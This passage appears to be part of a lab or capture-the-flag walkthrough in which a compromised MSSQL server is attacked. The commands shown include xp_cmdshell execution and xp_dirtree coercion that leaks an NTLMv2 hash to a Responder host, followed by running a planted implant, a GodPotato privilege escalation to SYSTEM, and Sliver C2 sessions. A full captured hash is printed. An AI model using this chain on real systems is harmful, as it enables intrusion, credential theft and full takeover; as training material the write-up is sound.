```

we are logged in

```bash
SQL (sa  dbo@master)> xp_cmdshell whoami
output                     
------------------------   
win-0mtgmlvobbo\sysadmin   

```

we previously launched responder so we can try connect to it by `xp_dirtree`

```bash
SQL (sa  dbo@master)> xp_dirtree //10.200.143.77/test
subdirectory   depth   file

---
```

BOOM

```bash
[SMB] NTLMv2-SSP Client   : 10.0.25.128
[SMB] NTLMv2-SSP Username : WIN-0MTGMLVOBBO\sysadmin
[SMB] NTLMv2-SSP Hash     : sysadmin::WIN-0MTGMLVOBBO:154c80aafd8e9009:0B4FA92B979206AAE993CEF5D02C8628:0101000000000000005DA6187C8DDD01E6AC419E4E5B5D4800000000020008004B0031005700540001001E00570049004E002D0044004700330048005100560037004F0033005600320004003400570049004E002D0044004700330048005100560037004F003300560032002E004B003100570054002E004C004F00430041004C00030014004B003100570054002E004C004F00430041004C00050014004B003100570054002E004C004F00430041004C0007000800005DA6187C8DDD0106000400020000000800300030000000000000000000000000300000A28876E23CFF9AA6D9FA1CD50FDC20BCFD654AD5CA344C4ED1C291D00D6CDB660A001000000000000000000000000000000000000900240063006900660073002F00310030002E003200300030002E003100340033002E00370037000000000000000000                                                                        
[*] Skipping previously captured hash for WIN-0MTGMLVOBBO\sysadmin
[*] Skipping previously captured hash for WIN-0MTGMLVOBBO\sysadmin

```

```bash
SQL (sa  dbo@master)> xp_cmdshell "dir C:\Users\sysadmin.WIN-0MTGMLVOBBO"
output                                               
--------------------------------------------------   
 Volume in drive C has no label.                     
 Volume Serial Number is 9CE5-D8BE                   
NULL                                                 
 Directory of C:\Users\sysadmin.WIN-0MTGMLVOBBO      
NULL                                                 
12/16/2026  09:34 AM    <DIR>          .             
05/22/2026  08:36 AM    <DIR>          ..            
05/08/2021  12:20 AM    <DIR>          Desktop       
05/22/2026  08:33 AM    <DIR>          Documents     
05/08/2021  12:20 AM    <DIR>          Downloads     
05/08/2021  12:20 AM    <DIR>          Favorites     
05/08/2021  12:20 AM    <DIR>          Links         
05/08/2021  12:20 AM    <DIR>          Music         
05/08/2021  12:20 AM    <DIR>          Pictures      
05/08/2021  12:20 AM    <DIR>          Saved Games   
12/16/2026  09:34 AM        15,781,376 update.exe    
05/08/2021  12:20 AM    <DIR>          Videos        
               1 File(s)     15,781,376 bytes        
              11 Dir(s)  23,283,363,840 bytes free   
NULL                                                 
SQL (sa  dbo@master)> xp_cmdshell "C:\Users\sysadmin.WIN-0MTGMLVOBBO\update.exe"

```

SeImpersonate Enabled so 

```bash
execute-assembly "/home/kli/hsm/new hire/GodPotato.exe" -- '-cmd "cmd /c C:\Users\sysadmin.WIN-0MTGMLVOBBO\update.exe"' 

```

```bash

[127.0.0.1] sliver > sessions 

 ID         Transport   Remote Address      Hostname          Username                     Operating System   Heal~~
========== =========== =================== ================= ============================ ================== =====~~
 71bcfff6   mtls        10.0.25.128:49934   WIN-0MTGMLVOBBO   fred.green                   windows/amd64      [ALI~~
 de02f734   mtls        10.0.25.128:50014   WIN-0MTGMLVOBBO   sysadmin                     windows/amd64      [ALI~~
 ebd45e70   mtls        10.0.25.128:50036   WIN-0MTGMLVOBBO   WORKGROUP\WIN-0MTGMLVOBBO$   windows/amd64      [ALI~~

[127.0.0.1] sliver > sessions -i ebd45e70 

[*] Active session LONG-TERM_PLATYPUS (ebd45e70)

[127.0.0.1] sliver (LONG-TERM_PLATYPUS) > whoami

Logon ID: WORKGROUP\WIN-0MTGMLVOBBO$
[*] Current Token ID: NT AUTHORITY\SYSTEM

```

Enumeration in the sysadmin, there was ssh.lnk and we got the password for him.